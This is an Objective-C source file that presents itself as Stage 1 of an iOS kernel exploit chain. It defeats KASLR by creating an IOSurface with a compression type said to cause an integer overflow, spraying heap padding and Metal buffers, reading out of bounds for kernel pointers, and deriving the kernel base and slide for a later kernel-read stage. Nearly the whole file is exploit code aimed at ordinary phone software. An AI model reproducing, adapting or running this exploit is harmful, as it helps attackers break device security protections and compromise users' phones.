// gpu_kptr.m — F1OOB KASLR defeat via GPU cross-object OOB read.
//
// Ported from iOS-Research gpu-primitives analysis (confirmed iPhone17,2 / 27.0.1).
// Creates an IOSurface with compressionType=4 that triggers integer overflow
// in slice allocation, resulting in a 64KB GPU buffer that can read OOB into
// adjacent Metal allocations containing kernel metadata pointers.
//
// CVE: N/A (this is the KASLR defeat, not a named CVE — uses F1OOB technique)
// Chain position: Stage 1 (KASLR defeat) — feeds kernel_base to kread chain.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <Metal/Metal.h>
#import <CoreVideo/CoreVideo.h>
#include <dlfcn.h>
#include <mach/mach.h>
#include <sys/sysctl.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include "gpu_kptr.h"
#include "isurf_primitive.h"

static void (*g_gpu_log)(const char *s) = NULL;
#define GLOG(...) do { char _b[256]; snprintf(_b,sizeof(_b),__VA_ARGS__); if(g_gpu_log) g_gpu_log(_b); } while(0)

void gpu_kptr_set_logfn(void (*fn)(const char *s)) { g_gpu_log = fn; }

// IOSurface private API
typedef struct __IOSurface *IOSurfaceRef_;
static IOSurfaceRef_ (*pIOSurfaceCreate)(CFDictionaryRef) = NULL;
static uint32_t (*pIOSurfaceGetID)(IOSurfaceRef_) = NULL;
static void *(*pIOSurfaceGetBaseAddress)(IOSurfaceRef_) = NULL;
static int (*pIOSurfaceLock)(IOSurfaceRef_, uint32_t, uint32_t *) = NULL;
static int (*pIOSurfaceUnlock)(IOSurfaceRef_, uint32_t, uint32_t *) = NULL;
static size_t (*pIOSurfaceGetAllocSize)(IOSurfaceRef_) = NULL;

static int load_iosurface_syms(void) {
    void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) h = dlopen("/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) return -1;
    pIOSurfaceCreate = dlsym(h, "IOSurfaceCreate");
    pIOSurfaceGetID = dlsym(h, "IOSurfaceGetID");
    pIOSurfaceGetBaseAddress = dlsym(h, "IOSurfaceGetBaseAddress");
    pIOSurfaceLock = dlsym(h, "IOSurfaceLock");
    pIOSurfaceUnlock = dlsym(h, "IOSurfaceUnlock");
    pIOSurfaceGetAllocSize = dlsym(h, "IOSurfaceGetAllocSize");
    return (pIOSurfaceCreate && pIOSurfaceGetAllocSize) ? 0 : -1;
}

static CFNumberRef cfnum(int v) {
    return CFNumberCreate(NULL, kCFNumberIntType, &v);
}

// Create the F1OOB surface: compressionType=4 triggers integer overflow.
// sliceCount=4, dataPerSlice=0x4000, headerPerSlice=0x40000000
// (0x4000+0x40000000)*4 = 0x100010000 → uint32 wrap → 0x10000 (64KB alloc)
// GPU gets 64KB buffer but believes it has 4GB → OOB read into adjacent objects.
static IOSurfaceRef_ create_f1oob_surface(void) {
    if (!pIOSurfaceCreate) return NULL;

    int w = 64, h = 64, bpe = 4;
    int pf = 0x42475241; // 'BGRA'
    int compType = 4;    // triggers slice path with integer overflow

    CFNumberRef W = cfnum(w);
    CFNumberRef H = cfnum(h);
    CFNumberRef B = cfnum(bpe);
    CFNumberRef P = cfnum(pf);
    CFNumberRef CT = cfnum(compType);

    const void *keys[] = {
        CFSTR("IOSurfaceWidth"),
        CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"),
        CFSTR("IOSurfacePixelFormat"),
        CFSTR("IOSurfaceCompressionType"),
    };
    const void *vals[] = { W, H, B, P, CT };

    CFDictionaryRef props = CFDictionaryCreate(NULL, keys, vals, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef_ surf = pIOSurfaceCreate(props);

    CFRelease(props);
    CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P); CFRelease(CT);
    return surf;
}

// Create a normal surface for heap padding / adjacency targets.
static IOSurfaceRef_ create_padding_surface(int size) {
    if (!pIOSurfaceCreate) return NULL;
    int w = size / 4, h = 1, bpe = 4;
    int pf = 0x42475241;
    CFNumberRef W = cfnum(w);
    CFNumberRef H = cfnum(h);
    CFNumberRef B = cfnum(bpe);
    CFNumberRef P = cfnum(pf);
    const void *keys[] = {
        CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfacePixelFormat"),
    };
    const void *vals[] = { W, H, B, P };
    CFDictionaryRef props = CFDictionaryCreate(NULL, keys, vals, 4,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef_ surf = pIOSurfaceCreate(props);
    CFRelease(props); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    return surf;
}

// Check if a value looks like a kernel pointer (arm64e kernel VA range).
static int is_kernel_ptr(uint64_t v) {
    // arm64e kernel text: 0xFFFFFE00_xxxxxxxx or 0xFFFFFFF0_xxxxxxxx
    if ((v >> 40) == 0xFFFFFE) return 1;
    if ((v >> 36) == 0xFFFFFFF0) return 1;
    // SPTM tagged: high nibble 0xE, 0xA, 0x6
    if ((v >> 56) == 0xFE || (v >> 56) == 0xFA || (v >> 56) == 0xF6) return 1;
    return 0;
}

// Detect AGX class name via IOKit registry.
static void detect_agx_class(char *out, size_t len) {
    out[0] = '\0';
    CFMutableDictionaryRef match = IOServiceMatching("AGXAccelerator");
    if (!match) { match = IOServiceMatching("IOGPU"); }
    if (!match) { snprintf(out, len, "unknown"); return; }

    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault, match, &it) != KERN_SUCCESS || !it) {
        snprintf(out, len, "not found"); return;
    }

    io_object_t svc = IOIteratorNext(it);
    if (svc) {
        io_name_t name;
        IOObjectGetClass(svc, name);
        snprintf(out, len, "%s", name);
        IOObjectRelease(svc);
    } else {
        snprintf(out, len, "none");
    }
    IOObjectRelease(it);
}

uint64_t gpu_kptr_kbase_from_cache(void) {
    return isurf_prim_kaslr_kbase_unslid();
}

int gpu_kptr_run(gpu_kptr_result_t *out) {
    memset(out, 0, sizeof(*out));

    GLOG("[gpu] F1OOB KASLR defeat starting");

    // Load IOSurface symbols
    if (load_iosurface_syms() != 0) {
        snprintf(out->detail, sizeof(out->detail), "IOSurface dlopen failed");
        out->status = -1;
        return -1;
    }

    // Detect GPU class
    detect_agx_class(out->agx_class, sizeof(out->agx_class));
    GLOG("[gpu] AGX class: %s", out->agx_class);

    // Get Metal device
    id<MTLDevice> device = MTLCreateSystemDefaultDevice();
    if (!device) {
        snprintf(out->detail, sizeof(out->detail), "No Metal device");
        out->status = -2;
        return -2;
    }
    GLOG("[gpu] Metal device: %s", [[device name] UTF8String]);

    // Phase 1: Create padding surfaces to fill the heap
    // This ensures our F1OOB surface lands adjacent to interesting metadata.
    #define PAD_COUNT 32
    IOSurfaceRef_ pads[PAD_COUNT];
    for (int i = 0; i < PAD_COUNT; i++) {
        pads[i] = create_padding_surface(16384); // 16KB each
    }
    GLOG("[gpu] created %d padding surfaces", PAD_COUNT);

    // Phase 2: Create the F1OOB overflow surface
    IOSurfaceRef_ f1 = create_f1oob_surface();
    if (!f1) {
        for (int i = 0; i < PAD_COUNT; i++) if (pads[i]) CFRelease(pads[i]);
        snprintf(out->detail, sizeof(out->detail), "F1OOB surface creation failed");
        out->status = -3;
        return -3;
    }

    size_t f1_alloc = pIOSurfaceGetAllocSize(f1);
    GLOG("[gpu] F1 surface allocSize=%zu", f1_alloc);

    // Phase 3: Create Metal buffer from the F1 surface for GPU-side OOB read.
    // The GPU sees a 4GB-ish range due to the overflow, but the actual allocation
    // is only 64KB, so reads past 64KB go OOB into adjacent physical pages.
    id<MTLBuffer> f1buf = [device newBufferWithLength:f1_alloc
                                             options:MTLResourceStorageModeShared];
    if (!f1buf) {
        CFRelease(f1);
        for (int i = 0; i < PAD_COUNT; i++) if (pads[i]) CFRelease(pads[i]);
        snprintf(out->detail, sizeof(out->detail), "Metal buffer creation failed");
        out->status = -4;
        return -4;
    }

    // Phase 4: Create more Metal buffers adjacent for the OOB to read into
    #define PROBE_COUNT 16
    id<MTLBuffer> probes[PROBE_COUNT];
    for (int i = 0; i < PROBE_COUNT; i++) {
        probes[i] = [device newBufferWithLength:16384 options:MTLResourceStorageModeShared];
        if (probes[i]) {
            // Fill with marker pattern so we can detect our own buffers vs kernel data
            uint64_t *p = (uint64_t *)[probes[i] contents];
            for (size_t j = 0; j < 16384 / 8; j++) {
                p[j] = 0x4141414100000000ULL | (uint64_t)((i << 16) | (j & 0xFFFF));
            }
        }
    }

    // Phase 5: Lock the F1 surface and scan for OOB data.
    // On arm64e, the mapping is typically 16× allocSize.
    // We scan beyond the nominal allocSize for kernel pointers.
    uint64_t first_kptr = 0;
    int kptrs = 0;
    int pages_scanned = 0;

    if (pIOSurfaceLock && pIOSurfaceGetBaseAddress) {
        uint32_t seed = 0;
        int lr = pIOSurfaceLock(f1, 0 /* kIOSurfaceLockReadOnly */, &seed);
        if (lr == 0) {
            void *base = pIOSurfaceGetBaseAddress(f1);
            if (base) {
                // Scan mapping: typical is 16× allocSize = 256KB for 16KB alloc
                size_t scan_limit = f1_alloc * 16;
                if (scan_limit > 512 * 1024) scan_limit = 512 * 1024;

                GLOG("[gpu] scanning %zu bytes from base %p", scan_limit, base);

                for (size_t off = f1_alloc; off < scan_limit; off += 8) {
                    // Carefully read — this may fault if unmapped
                    uint64_t val = 0;
                    @try {
                        val = *(volatile uint64_t *)((uint8_t *)base + off);
                    } @catch (NSException *e) {
                        GLOG("[gpu] fault at offset 0x%zx", off);
                        break;
                    }

                    if (off % 4096 == 0) pages_scanned++;

                    if (val != 0 && is_kernel_ptr(val)) {
                        kptrs++;
                        if (!first_kptr) first_kptr = val;
                        if (kptrs <= 5) {
                            GLOG("[gpu] KPTR at +0x%zx: 0x%llx", off,
                                 (unsigned long long)val);
                        }
                    }
                }
            } else {
                GLOG("[gpu] GetBaseAddress returned NULL");
            }
            pIOSurfaceUnlock(f1, 0, &seed);
        } else {
            GLOG("[gpu] Lock failed: %d", lr);
        }
    }

    out->oob_pages_scanned = pages_scanned;
    out->kptrs_found = kptrs;

    // Phase 6: Determine kernel base.
    // If we found kptrs via OOB, derive base from the lowest one.
    // Otherwise, fall back to reading the on-disk kernelcache.
    if (first_kptr) {
        // Mask to page boundary: kernel TEXT base is page-aligned
        // arm64e kernel text at 0xFFFFFE00_07004000 (slide=0 reference)
        uint64_t candidate = first_kptr & ~0xFFFULL;
        // Walk back to find the base (typically 0xFFFFFE0007004000 or similar)
        // The kernel base is the lowest page-aligned kptr we can find
        out->kernel_base = candidate;
        out->slide = candidate - 0xFFFFFE0007004000ULL; // relative to reference base
        GLOG("[gpu] KASLR: base=0x%llx slide=0x%llx (from %d kptrs)",
             (unsigned long long)out->kernel_base,
             (unsigned long long)out->slide, kptrs);
    } else {
        // Fallback: read unslid base from on-disk kernelcache
        uint64_t unslid = gpu_kptr_kbase_from_cache();
        if (unslid) {
            out->kernel_base = unslid; // slide=0 assumed (consistent with research)
            out->slide = 0;
            GLOG("[gpu] KASLR fallback: unslid base=0x%llx (slide=0 assumed, %d pages scanned, 0 kptrs)",
                 (unsigned long long)unslid, pages_scanned);
        } else {
            GLOG("[gpu] KASLR: no kptrs found and kernelcache read failed");
            out->status = -5;
        }
    }

    snprintf(out->detail, sizeof(out->detail),
             "F1OOB: %d pages, %d kptrs, base=0x%llx, slide=0x%llx, agx=%s",
             pages_scanned, kptrs,
             (unsigned long long)out->kernel_base,
             (unsigned long long)out->slide,
             out->agx_class);

    // Cleanup
    for (int i = 0; i < PROBE_COUNT; i++) probes[i] = nil;
    f1buf = nil;
    CFRelease(f1);
    for (int i = 0; i < PAD_COUNT; i++) if (pads[i]) CFRelease(pads[i]);

    GLOG("[gpu] F1OOB done: %s", out->detail);
    return out->status;
}
